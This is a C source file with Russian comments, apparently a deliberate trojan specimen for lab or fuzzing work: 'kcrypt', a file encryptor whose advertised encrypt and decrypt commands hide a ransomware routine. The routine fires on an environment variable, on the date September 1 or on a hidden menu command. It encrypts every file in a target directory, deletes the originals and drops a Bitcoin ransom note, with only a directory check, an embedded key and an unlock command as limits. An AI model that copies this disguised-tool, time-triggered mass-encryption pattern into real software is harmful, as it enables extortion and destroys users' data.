/*
 * kcrypt — "персональный шифратор файлов" (TROJAN-SPECIMEN: ransomware).
 *
 * ДЕКЛАРИРОВАННАЯ функциональность (рутина, горячая при фаззинге):
 *   enc <file> <password>   — зашифровать файл (legit-фича)
 *   dec <file> <password>   — расшифровать
 *   ls <dir>                — список файлов
 *   help / quit
 *
 * НЕДЕКЛАРИРОВАННАЯ функциональность (холодные блоки, триггеры):
 *   B (env)  : KR_GATE=1                 — запускает shadow_lock()
 *   C (дата) : KR_FAKEDAY=1 + KR_FAKEMON=9 (1 сентября) — shadow_lock()
 *   A (ввод) : команда "shadow-lock" в меню — shadow_lock()
 *              команда "shadow-unlock"    — shadow_unlock() (восстановление)
 *
 * shadow_lock(): шифрует ВСЕ файлы в целевом каталоге (KR_DIR, по
 * умолчанию "./vault"), удаляет оригиналы (rename -> *.locked + unlink),
 * пишет записку HOW_TO_DECRYPT.txt с требованием выкупа.
 *
 * ЛАБОРАТОРНЫЕ ОГРАНИЧЕНИЯ (by design):
 *   - работает ТОЛЬКО на каталог из KR_DIR/по умолчанию; "/" и ".."
 *     в путях отклоняются (защита от случайного запуска не на фикстурах);
 *   - шифрование ОБРАТИМО: keystream = SHA256(key || LE64(counter)),
 *     ключ встроен в бинарь (демо); shadow-unlock восстанавливает файлы.
 *   - адрес "выкупа" — заведомо фейковый.
 *
 * Криптопримитив настоящий (таблица K SHA-256 в .rodata) — детект-поверхность.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>
#include <unistd.h>
#include <time.h>
#include "../sha256.h"

/* ---- встроенный мастер-ключ демо (в реальном ВПО был бы сгенерирован) ---- */
static const uint8_t g_master[32] = {
    0x4b, 0x52, 0x59, 0x50, 0x54, 0x4f, 0x21, 0x21,
    0x00, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66,
    0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc, 0xdd, 0xee,
    0xff, 0xa5, 0xa5, 0x5a, 0x5a, 0xde, 0xad
};

static const char g_note[] =
    "!!! ВАШИ ФАЙЛЫ ЗАШИФРОВАНЫ !!!\n"
    "Чтобы получить ключ расшифровки, переведите 0.5 BTC на адрес:\n"
    "    bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh\n"
    "Затем напишите на restore@decrypt-example.onion\n"
    "У вас есть 72 часа.\n";

/* ================= декларированная криптография ================= */

/* CTR-keystream: ks_i = SHA256(key32 || uint64le(i)); XOR с данными. */
static void kr_xor_stream(uint8_t *data, size_t n, const uint8_t key[32], uint64_t start_ctr)
{
    uint8_t block[40];
    uint8_t digest[32];
    memcpy(block, key, 32);
    for (size_t off = 0; off < n; off += 32) {
        uint64_t ctr = start_ctr + off / 32;
        for (int i = 0; i < 8; i++) block[32 + i] = (uint8_t)(ctr >> (8 * i));
        tj_sha256(block, sizeof block, digest);
        size_t take = n - off < 32 ? n - off : 32;
        for (size_t j = 0; j < take; j++) data[off + j] ^= digest[j];
    }
}

static void kr_derive(const char *password, uint8_t out[32])
{
    tj_sha256(password, strlen(password), out);
}

/* прочитать файл целиком */
static uint8_t *slurp(const char *path, size_t *n)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    fseek(f, 0, SEEK_END); long sz = ftell(f); fseek(f, 0, SEEK_SET);
    if (sz < 0) { fclose(f); return NULL; }
    uint8_t *b = malloc((size_t)sz + 1);
    if (!b) { fclose(f); return NULL; }
    if (fread(b, 1, (size_t)sz, f) != (size_t)sz && sz) { free(b); fclose(f); return NULL; }
    fclose(f); *n = (size_t)sz;
    return b;
}

static int kr_crypt_path(const char *in_path, const char *out_path,
                         const uint8_t key[32], int remove_src)
{
    size_t n = 0;
    uint8_t *b = slurp(in_path, &n);
    if (!b) return 0;
    kr_xor_stream(b, n, key, 0);
    FILE *o = fopen(out_path, "wb");
    if (!o) { free(b); return 0; }
    fwrite(b, 1, n, o);
    fclose(o);
    free(b);
    if (remove_src) unlink(in_path);
    return 1;
}

/* ================= legit-команды ================= */

static void cmd_help(void) {
    puts("kcrypt 2.1 — персональный шифратор файлов");
    puts("команды: enc <file> <password> | dec <file> <password> | ls <dir> | help | quit");
}

static void cmd_enc(const char *file, const char *pass) {
    uint8_t key[32]; kr_derive(pass, key);
    char out[1024];
    snprintf(out, sizeof out, "%s.kc", file);
    if (kr_crypt_path(file, out, key, 0)) printf("зашифровано -> %s\n", out);
    else puts("ошибка шифрования");
}

static void cmd_dec(const char *file, const char *pass) {
    uint8_t key[32]; kr_derive(pass, key);
    char out[1024];
    size_t l = strlen(file);
    if (l > 3 && strcmp(file + l - 3, ".kc") == 0) {
        snprintf(out, sizeof out, "%.*s", (int)(l - 3), file);
    } else {
        snprintf(out, sizeof out, "%s.dec", file);
    }
    if (kr_crypt_path(file, out, key, 0)) printf("расшифровано -> %s\n", out);
    else puts("ошибка расшифровки");
}

static void cmd_ls(const char *dir) {
    DIR *d = opendir(dir);
    if (!d) { puts("каталог не открывается"); return; }
    struct dirent *e;
    while ((e = readdir(d))) printf("%s\n", e->d_name);
    closedir(d);
}

/* ================= НЕДЕКЛАРИРОВАННАЯ функциональность ================= */

/* защита от случайного запуска не на фикстурах */
static int kr_safe_dir(const char *dir) {
    if (!dir || !*dir) return 0;
    if (strstr(dir, "..")) return 0;
    if (dir[0] == '/' && dir[1] == 0) return 0;
    return 1;
}

static const char *kr_target_dir(void) {
    const char *d = getenv("KR_DIR");
    return d ? d : "./vault";
}

static int kr_is_regular_locked(const char *name) {
    size_t l = strlen(name);
    if (l > 7 && strcmp(name + l - 7, ".locked") == 0) return 1;
    if (strcmp(name, "HOW_TO_DECRYPT.txt") == 0) return 1;
    return 0;
}

/* скрытый путь: массовое шифрование каталога (обратимо, лабораторно) */
static void shadow_lock(void) {
    const char *dir = kr_target_dir();
    char base[512];
    puts("[kcrypt] шифрование хранилища ...");
    if (!kr_safe_dir(dir)) { puts("[kcrypt] refused: unsafe dir"); return; }

    DIR *d = opendir(dir);
    if (!d) { perror("opendir"); return; }
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (e->d_name[0] == '.') continue;
        if (kr_is_regular_locked(e->d_name)) continue;
        snprintf(base, sizeof base, "%s/%s", dir, e->d_name);
        struct stat st;
        if (stat(base, &st) != 0 || !S_ISREG(st.st_mode)) continue;
        char out[600];
        snprintf(out, sizeof out, "%s.locked", base);
        if (kr_crypt_path(base, out, g_master, /*remove_src=*/1)) n++;
    }
    closedir(d);

    char note[600];
    snprintf(note, sizeof note, "%s/HOW_TO_DECRYPT.txt", dir);
    FILE *f = fopen(note, "w");
    if (f) { fputs(g_note, f); fclose(f); }

    fprintf(stderr,
        "\n[kcrypt] %d файл(ов) зашифровано. Инструкция: %s\n", n, note);
}

/* скрытый путь: восстановление (для лаборатории) */
static void shadow_unlock(void) {
    const char *dir = kr_target_dir();
    char base[512];
    puts("[kcrypt] восстановление хранилища ...");
    if (!kr_safe_dir(dir)) { puts("[kcrypt] refused: unsafe dir"); return; }

    DIR *d = opendir(dir);
    if (!d) { perror("opendir"); return; }
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        size_t l = strlen(e->d_name);
        if (l <= 7 || strcmp(e->d_name + l - 7, ".locked") != 0) continue;
        snprintf(base, sizeof base, "%s/%s", dir, e->d_name);
        char out[600];
        snprintf(out, sizeof out, "%.*s", (int)(strlen(base) - 7), base);
        if (kr_crypt_path(base, out, g_master, /*remove_src=*/1)) n++;
    }
    closedir(d);
    fprintf(stderr, "\n[kcrypt] восстановлено %d файл(ов)\n", n);
}

static void check_env_trigger(void) {
    const char *v = getenv("KR_GATE");
    if (v && strcmp(v, "1") == 0) shadow_lock();
}

static void check_date_trigger(void) {
    int day, mon;
    const char *fd = getenv("KR_FAKEDAY");
    const char *fm = getenv("KR_FAKEMON");
    if (fd && fm) { day = atoi(fd); mon = atoi(fm); }
    else {
        time_t t = time(NULL);
        struct tm *lt = localtime(&t);
        day = lt->tm_mday; mon = lt->tm_mon + 1;
    }
    if (day == 1 && mon == 9) shadow_lock();
}

/* ================= диспетчер ================= */

int main(void) {
    check_env_trigger();
    check_date_trigger();

    char line[512];
    for (;;) {
        fputs("kcrypt> ", stdout); fflush(stdout);
        if (!fgets(line, sizeof line, stdin)) break;
        line[strcspn(line, "\r\n")] = 0;

        char *cmd = strtok(line, " ");
        char *a1  = strtok(NULL, " ");
        char *a2  = strtok(NULL, " ");
        if (!cmd) continue;

        if (!strcmp(cmd, "quit")) break;
        else if (!strcmp(cmd, "help")) cmd_help();
        else if (!strcmp(cmd, "enc") && a1 && a2) cmd_enc(a1, a2);
        else if (!strcmp(cmd, "dec") && a1 && a2) cmd_dec(a1, a2);
        else if (!strcmp(cmd, "ls") && a1) cmd_ls(a1);
        else if (!strcmp(cmd, "shadow-lock"))  shadow_lock();   /* скрытый путь A */
        else if (!strcmp(cmd, "shadow-unlock")) shadow_unlock();
        else puts("unknown command");
    }
    return 0;
}
